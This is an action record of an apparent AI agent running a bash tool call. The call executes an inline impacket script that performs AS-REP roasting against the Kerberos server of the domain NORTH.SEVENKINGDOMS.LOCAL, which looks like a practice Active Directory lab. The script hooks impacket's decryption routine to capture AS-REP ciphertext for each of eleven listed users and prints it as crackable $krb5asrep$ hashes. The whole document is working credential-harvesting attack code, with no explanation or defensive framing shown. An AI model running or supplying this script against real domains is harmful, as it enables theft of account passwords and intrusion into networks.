# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY'\nimport impacket.krb5.kerberosv5 as kv\nfrom impacket.krb5.kerberosv5 import getKerberosTGT\nfrom impacket.krb5.types import Principal\n\ncap={}\norig=kv.crypto.decrypt\ndef spy(etype, key, ciphertext, *a, **k):\n    cap[\"etype\"]=etype; cap[\"cipher\"]=bytes(ciphertext)\n    raise RuntimeError(\"captured-asrep\")\nkv.crypto.decrypt=spy\n\nDOMAIN=\"NORTH.SEVENKINGDOMS.LOCAL\"; KDC=\"192.168.56.11\"\nusers=[\"brandon.stark\",\"samwell.tarly\",\"hodor\",\"arya.stark\",\"rickon.stark\",\"jeor.mormont\",\"sansa.stark\",\"sql_svc\",\"jon.snow\",\"vagrant\",\"robb.stark\"]\nfor u in users:\n    cap.clear()\n    try:\n        cn=Principal(u, type=1); sn=Principal(\"krbtgt/%s\"%DOMAIN, type=2)\n        getKerberosTGT(cn, \"\", DOMAIN, b\"\", b\"\", b\"\", KDC, requestPAC=False, serverName=sn)\n        print(\"USER %s -\u003e TGT obtained (unexpected)\" % u, flush=True)\n    except Exception as e:\n        if \"cipher\" in cap:\n            raw=cap[\"cipher\"]\n            print(\"$krb5asrep$%d$%s@%s:%s$%s\" % (cap.get(\"etype\",23), u, DOMAIN, raw[:16].hex(), raw[16:].hex()), flush=True)\n        else:\n            print(\"USER %-16s -\u003e %s | %s\" % (u, type(e).__name__, str(e).replace(\"\\n\",\" \")[:100]), flush=True)\nPY","identifier":"asrep_capture_cipher","timeout":180}}
```

